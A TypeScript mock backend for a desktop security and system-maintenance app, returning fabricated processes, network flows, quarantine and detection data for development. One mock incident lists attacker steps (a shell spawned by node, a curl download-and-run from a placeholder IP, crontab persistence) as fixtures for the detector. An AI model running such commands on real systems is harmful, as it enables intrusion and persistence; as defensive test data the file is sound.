// Browser-only stand-in for the Rust commands, loaded by `call()` in tauri.ts
// when the frontend runs outside the Tauri webview during development. The
// data is fabricated; nothing here touches the real machine.

import type {
  CleanerCandidate,
  ConnectionView,
  Investigation,
  IpScope,
  NetFlag,
  QuarantineItem,
  RecoveredFile,
  RecoveryStatus,
  RecoveryVolume,
  NetworkSnapshot,
  PrivacyReport,
  SignatureInfo,
  CleanResult,
  DirEntryNode,
  SecurityReport,
  StartupReport,
  SystemSnapshot,
} from "./tauri";

const GB = 1024 ** 3;
const MB = 1024 ** 2;

const delay = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));
const jitter = (base: number, spread: number) => Math.max(0, Math.min(100, base + (Math.random() - 0.5) * spread));

let processes = [
  ["msedge.exe", 1.4 * GB, 6],
  ["Code.exe", 980 * MB, 12],
  ["Teams.exe", 720 * MB, 3],
  ["MsMpEng.exe", 410 * MB, 2],
  ["explorer.exe", 260 * MB, 1],
  ["OneDrive.exe", 140 * MB, 0.5],
  ["Docker Desktop.exe", 520 * MB, 4],
  ["dwm.exe", 180 * MB, 2],
].map(([name, memoryBytes, cpu], i) => ({ pid: 1200 + i * 137, name: name as string, memoryBytes: memoryBytes as number, cpu: cpu as number }));

let startup: StartupReport = {
  supported: true,
  isAdmin: false,
  entries: [
    { source: "hkcu-run", name: "OneDrive", command: '"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe" /background', location: "Registry (current user)", scope: "user", enabled: true },
    { source: "hkcu-run", name: "Docker Desktop", command: "C:\\Program Files\\Docker\\Docker\\Docker Desktop.exe", location: "Registry (current user)", scope: "user", enabled: true },
    { source: "hkcu-run", name: "Spotify", command: '"C:\\Users\\me\\AppData\\Roaming\\Spotify\\Spotify.exe" /minimized', location: "Registry (current user)", scope: "user", enabled: false },
    { source: "hklm-run", name: "SecurityHealth", command: "C:\\WINDOWS\\system32\\SecurityHealthSystray.exe", location: "Registry (all users)", scope: "machine", enabled: true },
    { source: "user-folder", name: "Notes.lnk", command: "C:\\Tools\\Notes\\notes.exe", location: "Startup folder (current user)", scope: "user", enabled: true },
  ].map((e) => ({ ...e, id: `${e.source}|${e.name}`, scope: e.scope as "user" | "machine", canToggle: e.scope === "user" })),
};

let junk: CleanerCandidate[] = [
  ["temp", "C:\\Users\\me\\AppData\\Local\\Temp\\vscode-updates", 412 * MB, "Windows temp file: vscode-updates"],
  ["browser", "C:\\Users\\me\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\Cache\\Cache_Data", 286 * MB, "Microsoft Edge Cache: Cache_Data"],
  ["recycle-bin", "::recycle-bin::", 1.2 * GB, "Recycle Bin: 37 item(s) on all drives"],
  ["crash-dumps", "C:\\Users\\me\\AppData\\Local\\CrashDumps\\Teams.exe.4412.dmp", 96 * MB, "Application crash dump: Teams.exe.4412.dmp"],
  ["cache", "C:\\Users\\me\\AppData\\Local\\D3DSCache\\a81c2f", 41 * MB, "DirectX shader cache: a81c2f"],
  ["browser", "C:\\Users\\me\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Code Cache\\js", 64 * MB, "Google Chrome Code Cache: js"],
].map(([category, path, sizeBytes, description]) => ({
  id: path as string,
  category: category as string,
  path: path as string,
  sizeBytes: sizeBytes as number,
  sizeComplete: true,
  description: description as string,
}));

function snapshot(): SystemSnapshot {
  const cores = Array.from({ length: 12 }, (_, i) => jitter(15 + (i % 3) * 10, 20));
  return {
    hostName: "DEV-LAPTOP",
    osVersion: "Windows 11 Enterprise 25H2",
    uptimeSeconds: 3 * 86400 + 4 * 3600 + 1260,
    cpuBrand: "Intel(R) Core(TM) Ultra 7 165H",
    cpuUsagePercent: cores.reduce((a, b) => a + b, 0) / cores.length,
    perCoreUsagePercent: cores,
    totalMemoryBytes: 32 * GB,
    usedMemoryBytes: 18.4 * GB + Math.random() * 0.4 * GB,
    totalSwapBytes: 8 * GB,
    usedSwapBytes: 1.1 * GB,
    disks: [
      { name: "Windows", mountPoint: "C:\\", totalBytes: 951 * GB, availableBytes: 212 * GB, fileSystem: "NTFS", isRemovable: false },
      { name: "USB", mountPoint: "E:\\", totalBytes: 64 * GB, availableBytes: 51 * GB, fileSystem: "exFAT", isRemovable: true },
    ],
    processCount: 287,
    topProcesses: processes.map((p) => ({
      pid: p.pid,
      name: p.name,
      cpuUsagePercent: jitter(p.cpu, p.cpu),
      memoryBytes: p.memoryBytes,
      exePath: `C:\\Program Files\\${p.name}`,
    })),
  };
}

function security(): SecurityReport {
  return {
    supported: true,
    score: 84,
    osName: "Windows 11 Enterprise",
    osBuild: "25H2 (build 26200.9711)",
    isAdmin: false,
    error: null,
    checks: [
      { id: "antivirus", category: "Malware protection", title: "Antivirus real-time protection", status: "pass", detail: "Microsoft Defender real-time protection is on", remediation: null, weight: 3 },
      { id: "av-signatures", category: "Malware protection", title: "Antivirus definitions up to date", status: "pass", detail: "Definitions are 0 day(s) old", remediation: null, weight: 2 },
      { id: "tamper-protection", category: "Malware protection", title: "Defender tamper protection", status: "warn", detail: "Tamper protection is off", remediation: "Open Windows Security > Virus & threat protection settings and turn on Tamper Protection.", weight: 1 },
      { id: "smartscreen", category: "Malware protection", title: "SmartScreen for apps and files", status: "pass", detail: "SmartScreen checks downloaded apps and files", remediation: null, weight: 1 },
      { id: "firewall", category: "Network", title: "Firewall enabled on all profiles", status: "pass", detail: "Domain, private and public profiles are protected", remediation: null, weight: 3 },
      { id: "smb1", category: "Network", title: "Legacy SMBv1 file sharing disabled", status: "pass", detail: "SMBv1 is disabled", remediation: null, weight: 2 },
      { id: "rdp", category: "Network", title: "Remote Desktop exposure", status: "warn", detail: "Remote Desktop is on (Network Level Authentication required)", remediation: "If you don't use it, turn off Settings > System > Remote Desktop. Otherwise require Network Level Authentication.", weight: 2 },
      { id: "bitlocker", category: "Data protection", title: "System drive encrypted (BitLocker)", status: "fail", detail: "The system drive is not encrypted", remediation: 'Search for "Manage BitLocker" and turn it on for the system drive.', weight: 3 },
      { id: "uac", category: "Accounts", title: "User Account Control", status: "pass", detail: "UAC is enabled", remediation: null, weight: 3 },
      { id: "auto-logon", category: "Accounts", title: "No stored auto-logon password", status: "pass", detail: "Automatic logon with a stored password is not configured", remediation: null, weight: 2 },
      { id: "guest-account", category: "Accounts", title: "Guest account disabled", status: "unknown", detail: "Could not be read (may require running as administrator)", remediation: 'Run "net user Guest /active:no" from an administrator terminal.', weight: 1 },
      { id: "secure-boot", category: "Device", title: "Secure Boot", status: "pass", detail: "Secure Boot is on", remediation: null, weight: 2 },
      { id: "windows-update", category: "Device", title: "Recent Windows updates", status: "pass", detail: "Last update installed 19 day(s) ago", remediation: null, weight: 3 },
    ],
  };
}

function tree(path: string, depth: number): DirEntryNode {
  const names = ["Documents", "Downloads", "AppData", "Pictures", "Videos", "Projects", "Desktop", "notes.txt", "backup.zip"];
  const children =
    depth >= 2
      ? []
      : names.map((name, i) => {
          const isDir = !name.includes(".");
          const childPath = `${path.replace(/\\$/, "")}\\${name}`;
          return isDir ? tree(childPath, depth + 1) : { name, path: childPath, sizeBytes: (i + 1) * 37 * MB, isDir: false, children: [], omittedChildren: 0 };
        });
  const own = depth >= 2 ? (Math.random() * 4 + 0.2) * GB : 0;
  const sizeBytes = own + children.reduce((s, c) => s + c.sizeBytes, 0);
  children.sort((a, b) => b.sizeBytes - a.sizeBytes);
  return { name: path.split("\\").filter(Boolean).pop() ?? path, path, sizeBytes, isDir: true, children, omittedChildren: 0 };
}

const signed = (signer: string) => ({ status: "Valid", signer });

// [process, exe, signature, remote ip, port, dns names, scope, flags, chance this poll]
const NET_FLOWS: [string, string, SignatureInfo | null, string, number, string[], IpScope, NetFlag[], number][] = [
  ["msedge.exe", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", signed("Microsoft Corporation"), "13.107.21.200", 443, ["www.bing.com"], "public", [], 0.9],
  ["msedge.exe", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", signed("Microsoft Corporation"), "142.250.185.78", 443, ["www.youtube.com"], "public", [], 0.6],
  ["msedge.exe", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", signed("Microsoft Corporation"), "151.101.1.69", 443, ["stackoverflow.com"], "public", [], 0.5],
  ["Teams.exe", "C:\\Users\\me\\AppData\\Local\\Microsoft\\Teams\\ms-teams.exe", signed("Microsoft Corporation"), "52.113.194.132", 443, ["teams.microsoft.com"], "public", [], 1],
  // DNS-name findings (src/lib/domains.ts) and the watchlist act on these.
  ["svchost32.exe", "C:\\Users\\me\\AppData\\Roaming\\svchost32.exe", { status: "NotSigned", signer: null }, "94.130.12.27", 3333, ["pool.supportxmr.com"], "public",
    [
      { code: "unsigned", severity: "medium", message: "Executable is not digitally signed" },
      { code: "suspicious-location", severity: "high", message: "Running from a user-writable folder (appdata\\roaming)" },
    ],
    1,
  ],
  ["sync-agent.exe", "C:\\Program Files\\SyncAgent\\sync-agent.exe", signed("Sync Agent Ltd"), "185.199.110.10", 443, ["jj-files.duckdns.org"], "public", [], 1],
  ["sync-agent.exe", "C:\\Program Files\\SyncAgent\\sync-agent.exe", signed("Sync Agent Ltd"), "104.20.208.21", 443, ["pastebin.com"], "public", [], 1],
  ["helper.exe", "C:\\ProgramData\\helper\\helper.exe", signed("Helper Software"), "45.9.148.114", 443, ["kq7vx2mzr9tbw.top"], "public", [], 1],
  ["msedge.exe", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", signed("Microsoft Corporation"), "66.254.114.41", 443, ["www.adultvideo-example.xxx"], "public", [], 1],
  ["Teams.exe", "C:\\Users\\me\\AppData\\Local\\Microsoft\\Teams\\ms-teams.exe", signed("Microsoft Corporation"), "52.114.128.10", 3478, ["worldaz.relay.teams.microsoft.com"], "public", [], 0.7],
  ["OneDrive.exe", "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", signed("Microsoft Corporation"), "13.107.42.12", 443, ["my.microsoftpersonalcontent.com"], "public", [], 0.8],
  ["Code.exe", "C:\\Users\\me\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", signed("Microsoft Corporation"), "140.82.112.21", 443, ["api.github.com"], "public", [], 0.7],
  ["Code.exe", "C:\\Users\\me\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", signed("Microsoft Corporation"), "13.107.5.80", 443, ["marketplace.visualstudio.com"], "public", [], 0.3],
  ["node.exe", "C:\\Program Files\\nodejs\\node.exe", signed("OpenJS Foundation"), "104.16.23.35", 443, ["registry.npmjs.org"], "public", [], 0.4],
  ["svchost.exe", "C:\\Windows\\System32\\svchost.exe", signed("Microsoft Windows"), "20.42.65.92", 443, ["v10.events.data.microsoft.com"], "public", [], 0.6],
  ["Spotify.exe", "C:\\Users\\me\\AppData\\Roaming\\Spotify\\Spotify.exe", signed("Spotify AB"), "35.186.224.25", 443, ["spclient.wg.spotify.com"], "public", [], 0.8],
  [
    "updater.exe", "C:\\Users\\me\\Downloads\\free-tool\\updater.exe", { status: "NotSigned", signer: null }, "185.220.101.42", 4444, [], "public",
    [
      { code: "unsigned", severity: "medium", message: "Executable is not digitally signed" },
      { code: "suspicious-location", severity: "high", message: "Running from a user-writable folder (downloads)" },
      { code: "raw-ip", severity: "info", message: "Connected by IP address with no matching DNS lookup" },
      { code: "unusual-port", severity: "medium", message: "Uncommon remote port 4444" },
    ],
    0.5,
  ],
  [
    "PDFHelper.exe", "C:\\Program Files\\PDFHelper\\PDFHelper.exe", signed("PDF Helper Ltd"), "45.33.32.156", 8081, [], "public",
    [
      { code: "raw-ip", severity: "info", message: "Connected by IP address with no matching DNS lookup" },
      { code: "unusual-port", severity: "medium", message: "Uncommon remote port 8081" },
    ],
    0.4,
  ],
  ["Docker Desktop.exe", "C:\\Program Files\\Docker\\Docker\\Docker Desktop.exe", signed("Docker Inc"), "127.0.0.1", 2375, [], "loopback", [], 1],
  ["Code.exe", "C:\\Users\\me\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", signed("Microsoft Corporation"), "192.168.1.20", 22, [], "private", [], 0.5],
];

function network(): NetworkSnapshot {
  const connections: ConnectionView[] = [];
  NET_FLOWS.forEach(([processName, exePath, signature, remoteAddress, remotePort, remoteHosts, remoteScope, flags, chance], i) => {
    if (quarantine.some((q) => q.originalPath === exePath)) return;
    if (Math.random() > chance) return;
    const sockets = 1 + Math.floor(Math.random() * 3);
    for (let s = 0; s < sockets; s++) {
      const localPort = 50000 + i * 10 + s;
      connections.push({
        id: `TCP|${localPort}|${remoteAddress}|${remotePort}|${2000 + i}`,
        protocol: "TCP",
        state: "ESTABLISHED",
        localAddress: remoteScope === "loopback" ? "127.0.0.1" : "10.0.0.5",
        localPort,
        remoteAddress,
        remotePort,
        remoteScope,
        remoteHosts,
        service: remotePort === 443 ? "HTTPS" : remotePort === 22 ? "SSH" : null,
        pid: 2000 + i,
        processName,
        exePath,
        signature,
        flags,
      });
    }
  });
  return {
    supported: true,
    capturedAtMs: Date.now(),
    connections,
    listeners: [
      { protocol: "TCP", address: "0.0.0.0", port: 135, allInterfaces: true, service: "RPC", pid: 1932, processName: "svchost.exe", exePath: null },
      { protocol: "TCP", address: "0.0.0.0", port: 445, allInterfaces: true, service: "SMB", pid: 4, processName: "System", exePath: null },
      { protocol: "TCP", address: "0.0.0.0", port: 1433, allInterfaces: true, service: "SQL Server", pid: 3233, processName: "sqlservr.exe", exePath: null },
      { protocol: "TCP", address: "127.0.0.1", port: 5173, allInterfaces: false, service: null, pid: 7120, processName: "node.exe", exePath: null },
    ],
    dnsNamesKnown: 312,
    siteNames: { source: "dnsCache", watcherAvailable: false, watcher: null },
    error: null,
  };
}

let quarantine: QuarantineItem[] = [];

function investigation(path: string): Investigation {
  const suspicious = path.toLowerCase().includes("downloads");
  const name = path.split("\\").pop() ?? path;
  return {
    path,
    protectedReason: path.toLowerCase().startsWith("c:\windows\\") ? "This is a Windows system file. Removing it could break Windows; use a Defender scan instead." : null,
    isAdmin: false,
    file: {
      exists: !quarantine.some((q) => q.originalPath === path),
      sizeBytes: suspicious ? 2_481_152 : 48_211_456,
      createdUtc: "2026-11-03T21:14:09Z",
      modifiedUtc: "2026-11-03T21:14:09Z",
      sha256: suspicious ? "9f2c1e5d0b7a4c3e8f6d2a1b0c9e8d7f6a5b4c3d2e1f0a9b8c7d6e5f4a3b2c1d" : "4b0e3c2a1f9e8d7c6b5a49382716051f4e3d2c1b0a9f8e7d6c5b4a3928170615",
      signatureStatus: suspicious ? "NotSigned" : "Valid",
      signer: suspicious ? null : "Microsoft Corporation",
      productName: suspicious ? "Free Tool Updater" : name.replace(".exe", ""),
      companyName: suspicious ? null : "Microsoft Corporation",
      fileDescription: suspicious ? "Updater" : null,
      zoneId: suspicious ? 3 : null,
      referrerUrl: suspicious ? "https://free-pdf-tools.example/download?ref=ads&campaign=839" : null,
      hostUrl: suspicious ? "https://cdn-files.example/dl/free-tool-setup.zip?token=f81c0a77e2&exp=1793800000" : null,
      scheduledTasks: suspicious
        ? [{ path: "\\", name: "FreeToolUpdateCheck", state: "Ready", command: `${path} /check /silent` }]
        : [],
      services: [],
      installedProgram: suspicious ? null : { name: name.replace(".exe", ""), publisher: "Microsoft Corporation", installLocation: path.slice(0, path.lastIndexOf("\\") + 1) },
    },
    instances: suspicious
      ? [{ pid: 2011, commandLine: `"${path}" /background`, startedAtMs: Date.now() - 42 * 60_000, parentPid: 1300, parentName: "taskeng.exe", parentExe: "C:\Windows\System32\taskeng.exe" }]
      : [{ pid: 2000, commandLine: `"${path}"`, startedAtMs: Date.now() - 3 * 3600_000, parentPid: 1100, parentName: "explorer.exe", parentExe: "C:\Windows\explorer.exe" }],
    startupEntries: suspicious
      ? [{ id: "hkcu-run|FreeToolUpdater", source: "hkcu-run", name: "FreeToolUpdater", command: `"${path}" /background`, location: "Registry (current user)", scope: "user", enabled: true, canToggle: true }]
      : [],
    originSummary: suspicious
      ? [
          "Downloaded from https://cdn-files.example/dl/free-tool-setup.zip?…",
          "The download was started from the page https://free-pdf-tools.example/download?…",
          "Currently launched by taskeng.exe",
          "Started by the scheduled task \FreeToolUpdateCheck",
          "Not digitally signed: the publisher can't be verified",
        ]
      : [`Part of the installed program "${name.replace(".exe", "")}" by Microsoft Corporation`, "Currently launched by explorer.exe", "Digitally signed by Microsoft Corporation"],
  };
}

let installedApps = [
  { id: "hklm64|7-Zip", name: "7-Zip 24.08 (x64)", publisher: "Igor Pavlov", version: "24.08", installDate: "2025-03-02", sizeBytes: 5_905_408, location: "C:\\Program Files\\7-Zip\\", scope: "machine", canUninstall: true },
  { id: "hkcu|Code", name: "Microsoft Visual Studio Code (User)", publisher: "Microsoft Corporation", version: "1.106.0", installDate: "2026-10-30", sizeBytes: 412_000_000, location: "C:\\Users\\me\\AppData\\Local\\Programs\\Microsoft VS Code\\", scope: "user", canUninstall: true },
  { id: "hklm64|Docker Desktop", name: "Docker Desktop", publisher: "Docker Inc.", version: "4.48.0", installDate: "2026-09-14", sizeBytes: 3_200_000_000, location: "C:\\Program Files\\Docker\\Docker", scope: "machine", canUninstall: true },
  { id: "hklm32|{PDF-HELPER}", name: "PDF Helper", publisher: "PDF Helper Ltd", version: "2.1.0", installDate: "2026-11-12", sizeBytes: 48_000_000, location: "C:\\Program Files (x86)\\PDFHelper", scope: "machine", canUninstall: true },
  { id: "hkcu|free-tool", name: "Free Tool Updater", publisher: "", version: "1.0", installDate: "2026-11-16", sizeBytes: 2_400_000, location: "C:\\Users\\me\\Downloads\\free-tool", scope: "user", canUninstall: true },
  { id: "hklm64|{OFFICE}", name: "Microsoft 365 Apps for enterprise - en-us", publisher: "Microsoft Corporation", version: "16.0.19127.20264", installDate: null, sizeBytes: null, location: "C:\\Program Files\\Microsoft Office", scope: "machine", canUninstall: true },
  { id: "hklm64|{GIT}", name: "Git", publisher: "The Git Development Community", version: "2.51.0", installDate: "2026-08-01", sizeBytes: 360_000_000, location: "C:\\Program Files\\Git\\", scope: "machine", canUninstall: true },
  { id: "hklm64|{NODE}", name: "Node.js", publisher: "Node.js Foundation", version: "22.20.0", installDate: "2026-07-21", sizeBytes: 98_000_000, location: "C:\\Program Files\\nodejs\\", scope: "machine", canUninstall: false },
];

const DRIVERS = [
  { device: "Intel(R) Wi-Fi 6E AX211 160MHz", deviceClass: "NET", provider: "Intel", version: "23.110.0.5", date: "2025-03-11", signed: true, signer: "Microsoft Windows Hardware Compatibility Publisher", inf: "oem42.inf" },
  { device: "Intel(R) Iris(R) Xe Graphics", deviceClass: "DISPLAY", provider: "Intel Corporation", version: "32.0.101.6129", date: "2024-10-02", signed: true, signer: "Microsoft Windows Hardware Compatibility Publisher", inf: "oem51.inf" },
  { device: "Realtek High Definition Audio", deviceClass: "MEDIA", provider: "Realtek Semiconductor Corp.", version: "6.0.9549.1", date: "2023-08-10", signed: true, signer: "Microsoft Windows Hardware Compatibility Publisher", inf: "oem12.inf" },
  { device: "USB Serial Device (COM3)", deviceClass: "PORTS", provider: "Prolific", version: "3.3.2.105", date: "2008-10-27", signed: true, signer: "Microsoft Windows Hardware Compatibility Publisher", inf: "oem7.inf" },
  { device: "Game Controller Filter", deviceClass: "HIDCLASS", provider: "Unknown Vendor", version: "1.0.0.1", date: "2019-05-14", signed: false, signer: "", inf: "oem88.inf" },
  { device: "Microsoft ACPI-Compliant System", deviceClass: "SYSTEM", provider: "Microsoft", version: "10.0.26100.1", date: "2006-06-21", signed: true, signer: "Microsoft Windows", inf: "acpi.inf" },
  { device: "Standard NVM Express Controller", deviceClass: "SCSIADAPTER", provider: "Microsoft", version: "10.0.26100.1882", date: "2006-06-21", signed: true, signer: "Microsoft Windows", inf: "stornvme.inf" },
  { device: "HID Keyboard Device", deviceClass: "KEYBOARD", provider: "Microsoft", version: "10.0.26100.1", date: "2006-06-21", signed: true, signer: "Microsoft Windows", inf: "keyboard.inf" },
];

const recovery = { scan: 0, startedAt: 0, stopped: false, deep: true };
const RECOVERY_MOCK_MS = 6000;
const recoveryFiles: RecoveredFile[] = Array.from({ length: 240 }, (_, id): RecoveredFile => {
  const named = id < 90;
  const [group, ext, size] = ([["Photo", "jpg", 3_400_000], ["Photo", "png", 820_000], ["Video", "mp4", 86_000_000], ["Document", "pdf", 410_000], ["Document", "docx", 58_000]] as const)[id % 5];
  return {
    id,
    name: named ? `${ext === "jpg" || ext === "mp4" ? "IMG_" : "Report "}${1200 + id}.${ext}` : `${group} ${String(id + 1).padStart(5, "0")}.${ext}`,
    folder: named ? (id % 2 ? "DCIM/100APPLE" : "Documents/2026") : null,
    sizeBytes: size + id * 1311,
    modifiedMs: named ? Date.UTC(2026, 10, 1) + id * 3_600_000 : null,
    condition: id % 17 === 3 ? "lost" : id % 11 === 5 ? "damaged" : ext === "jpg" || ext === "png" ? "good" : "unknown",
    carved: !named,
  };
});

function recoveryStatus(scan: number, from: number): RecoveryStatus {
  const part = recovery.scan ? Math.min(1, (Date.now() - recovery.startedAt) / RECOVERY_MOCK_MS) : 0;
  const count = recovery.deep ? Math.floor(90 + 150 * part) : 90;
  const total = 31_900_000_000;
  return {
    scan: recovery.scan,
    phase: !recovery.scan ? "idle" : recovery.stopped ? "stopped" : part < 1 && recovery.deep ? "searching" : "done",
    sourceName: recovery.scan ? "SD CARD" : null,
    fileSystem: recovery.scan ? "exFAT" : null,
    doneBytes: total * part,
    totalBytes: recovery.deep ? total : 0,
    notes: [],
    error: null,
    found: recovery.scan ? count : 0,
    files: recovery.scan ? recoveryFiles.slice(scan === recovery.scan ? from : 0, count) : [],
    saving: false,
    savedBytes: 0,
    savingTotal: 0,
  };
}

export async function mockInvoke<T>(command: string, args: Record<string, unknown> = {}): Promise<T> {
  switch (command) {
    case "get_system_snapshot":
      return snapshot() as T;
    case "kill_process":
      processes = processes.filter((p) => p.pid !== args.pid);
      return undefined as T;
    case "scan_directory":
      await delay(600);
      return tree(String(args.path), 0) as T;
    case "recovery_volumes":
      await delay(300);
      return [
        { id: "E", name: "SD CARD", fileSystem: "exFAT", sizeBytes: 31_900_000_000, mountPoint: "E:\\", removable: true, ssd: false, blocked: null },
        { id: "D", name: "Data", fileSystem: "NTFS", sizeBytes: 2_000_000_000_000, mountPoint: "D:\\", removable: false, ssd: false, blocked: null },
        { id: "C", name: "Windows", fileSystem: "NTFS", sizeBytes: 512_000_000_000, mountPoint: "C:\\", removable: false, ssd: true, blocked: null },
        { id: "F", name: "Backup", fileSystem: "BitLocker", sizeBytes: 1_000_000_000_000, mountPoint: "F:\\", removable: true, ssd: false, blocked: "This volume is encrypted. Unlock it first, then refresh." },
      ] satisfies RecoveryVolume[] as T;
    case "recovery_start":
      Object.assign(recovery, { scan: recovery.scan + 1, startedAt: Date.now(), stopped: false, deep: Boolean(args.deep) });
      return undefined as T;
    case "recovery_status":
      return recoveryStatus(Number(args.scan), Number(args.from)) as T;
    case "recovery_stop":
      recovery.stopped = true;
      return undefined as T;
    case "recovery_preview":
      return { kind: "none", reason: "No preview in demo mode" } as T;
    case "recovery_save": {
      await delay(1200);
      const ids = args.ids as number[];
      return { folder: `${args.dest}\\Recovered files`, saved: ids.length, savedBytes: ids.reduce((n, id) => n + recoveryFiles[id].sizeBytes, 0), stopped: false, failed: [] } as T;
    }
    case "get_network_snapshot":
      return network() as T;
    case "get_privacy_info":
      return { platform: "windows", supported: true, tool: "pktmon", note: "Uses Windows' built-in Packet Monitor. Windows will ask for administrator permission." } as T;
    case "run_privacy_capture":
      await delay(2500);
      return privacyReport(Number(args.seconds ?? 30)) as T;
    case "investigate_program":
      await delay(1500);
      return investigation(String(args.path)) as T;
    case "stop_program":
      await delay(300);
      return 1 as T;
    case "defender_scan":
      await delay(2500);
      return { threatFound: String(args.path).toLowerCase().includes("downloads"), message: String(args.path).toLowerCase().includes("downloads") ? "Microsoft Defender found a threat and is removing it. Check Windows Security > Protection history for details." : "Microsoft Defender found no threats in this file." } as T;
    case "block_program_network":
      throw new Error("Windows denied the change. Restart EncShield with \"Run as administrator\" and try again.");
    case "disable_program_task":
      return undefined as T;
    case "quarantine_program": {
      const path = String(args.path);
      const item: QuarantineItem = { id: `${Date.now()}-x`, originalPath: path, fileName: path.split("\\").pop() ?? path, sizeBytes: 2_481_152, sha256: null, quarantinedAtMs: Date.now() };
      quarantine = [item, ...quarantine];
      processes = processes.filter((p) => !path.endsWith(p.name));
      return item as T;
    }
    case "list_quarantine":
      return [...quarantine] as T;
    case "restore_quarantined":
    case "delete_quarantined":
      quarantine = quarantine.filter((q) => q.id !== args.id);
      return undefined as T;
    case "reveal_in_file_manager":
      return undefined as T;
    case "scan_cleaner_candidates":
      await delay(700);
      return [...junk].sort((a, b) => b.sizeBytes - a.sizeBytes) as T;
    case "clean_items": {
      const paths = (args.request as { paths: string[] }).paths;
      junk = junk.filter((c) => !paths.includes(c.path));
      return paths.map((path): CleanResult => ({ path, success: true, error: null })) as T;
    }
    case "run_security_checks":
      await delay(1200);
      return security() as T;
    case "list_startup_entries":
      await delay(400);
      return structuredClone(startup) as T;
    case "set_startup_entry_enabled":
      startup = { ...startup, entries: startup.entries.map((e) => (e.id === args.id ? { ...e, enabled: Boolean(args.enabled) } : e)) };
      return undefined as T;
    case "list_installed_apps":
      await delay(500);
      return { isAdmin: false, apps: [...installedApps] } as T;
    case "uninstall_app":
      installedApps = installedApps.filter((a) => a.id !== args.id);
      return undefined as T;
    case "list_drivers":
      await delay(800);
      return { drivers: DRIVERS } as T;
    case "get_power_info": {
      const perf = 60 + Math.round(Math.random() * 60);
      return {
        cpuName: "Intel Core i7-1360P",
        baseMhz: 2200,
        cores: 12,
        logical: 16,
        performancePct: perf,
        corePerformancePct: Array.from({ length: 16 }, () => perf - 20 + Math.round(Math.random() * 40)),
        thermalZones: [
          { name: "CPUZ", celsius: 55 + Math.round(Math.random() * 15) },
          { name: "BATZ", celsius: 31 },
          { name: "CHGZ", celsius: 44 },
        ],
        batteryPercent: 87,
        onAc: false,
        powerPlan: "Balanced",
      } as T;
    }
    case "ai_http": {
      // Mock mode has no server side: call directly (works with APIs that allow browser requests, e.g. a local test API).
      const r = args.request as { url: string; method: string; headers: [string, string][]; body: string | null };
      const res = await fetch(r.url, { method: r.method, headers: r.headers, body: r.body ?? undefined });
      const headers: [string, string][] = [];
      res.headers.forEach((value, name) => headers.push([name, value]));
      return { status: res.status, headers, body: await res.text() } as T;
    }
    case "facelock":
      return faceLockMock(args.args as string[]) as T;
    case "facelock_update":
      return "FaceLock installed and running." as T;
    case "get_sensor_report":
      return sensorMock() as T;
    case "get_admin_access":
      return adminAccessMock(Number(args.hours ?? 24)) as T;
    case "get_site_visits":
      return {
        visits: [
          { atMs: Date.now() - 42 * 60_000, host: "www.pornhub.com", browser: "Chrome", adult: true },
          { atMs: Date.now() - 50 * 60_000, host: "news.example.com", browser: "Chrome", adult: false },
        ],
        sources: [
          { browser: "Chrome", status: "ok", detail: null },
          { browser: "Safari", status: "needsAccess", detail: "macOS protects Safari's history: give EncShield Full Disk Access in System Settings › Privacy & Security to include it." },
        ],
      } as T;
    case "get_live_report": {
      const t = Date.now() - 4 * 60_000;
      const ref = (pid: number, name: string, exe: string, cmd: string) => ({ pid, name, exe, cmd });
      const flag = (code: string, message: string) => ({ code, severity: "high" as const, message });
      return {
        supported: true,
        running: true,
        stats: { startedAtMs: Date.now() - 3_600_000, intervalMs: 100, ticks: 36_000, processesChecked: 2_841, avgTickUs: 900, maxTickUs: 7_400, services: 6, lastSocketReadMs: Date.now() - 1_500 },
        incidents: [
          {
            id: "mock-1",
            startedAtMs: t,
            lastAtMs: t + 9_200,
            severity: "high",
            title: "node started sh",
            summary: "node accepts connections from other machines and just started a shell or downloader. If you didn't cause this, it may have been exploited (remote code execution).",
            origin: ref(5120, "node", "/usr/local/bin/node", "node /srv/app/server.js"),
            suspect: ref(31877, "sh", "/bin/sh", "sh -c id; uname -a"),
            preexisting: false,
            steps: [
              { atMs: t, kind: "trigger", pid: 31877, process: "sh", detail: "sh -c id; uname -a", flags: [{ code: "shell-from-network-service", severity: "medium", message: "sh was started by node, which accepts connections from other machines: this is what remote code execution looks like" }] },
              { atMs: t + 40, kind: "recon", pid: 31878, process: "id", detail: "id", flags: [] },
              { atMs: t + 70, kind: "recon", pid: 31879, process: "uname", detail: "uname -a", flags: [] },
              { atMs: t + 6_100, kind: "download", pid: 31902, process: "curl", detail: "curl -s http://203.0.113.50/k.sh", flags: [flag("download-and-run", "Downloads a script and runs it in one command")] },
              { atMs: t + 6_900, kind: "connect", pid: 31902, process: "curl", detail: "Connected to 203.0.113.50 port 80", flags: [] },
              { atMs: t + 9_200, kind: "persist", pid: 31930, process: "crontab", detail: "crontab /tmp/.c", flags: [] },
            ],
          },
        ],
        error: null,
      } as T;
    }
    case "run_live_self_test":
      return 4242 as T;
    case "get_firewall_report": {
      const rule = (id: string, action: "allow" | "block", findings: { level: "info" | "warn" | "risk"; message: string }[] = [], origin = "user") => ({
        id, name: id.split("/").pop()!.replace(/\.app$/, ""), direction: "in", action, enabled: true, program: id, protocol: null, ports: null, remote: null, profiles: null, origin, findings,
      });
      return {
        os: "macos", backend: "macOS Application Firewall", available: true, enabled: true, rulesLoaded: true, readNeedsAdmin: false, canEdit: true,
        capabilities: { byProgram: true, byPort: false, outbound: false, remote: false, programRequired: true },
        note: "macOS rules are per program and decide whether it may accept incoming connections. Outgoing traffic isn't filtered by the built-in firewall.",
        error: null,
        settings: [
          { id: "firewall", label: "Firewall", value: "On", level: null, hint: null, fixable: false },
          { id: "stealth", label: "Stealth mode", value: "Off", level: "warn", hint: "Off: this Mac answers pings and port probes, so scanners on the network can find it.", fixable: true },
          { id: "blockall", label: "Block all incoming", value: "Off", level: null, hint: null, fixable: false },
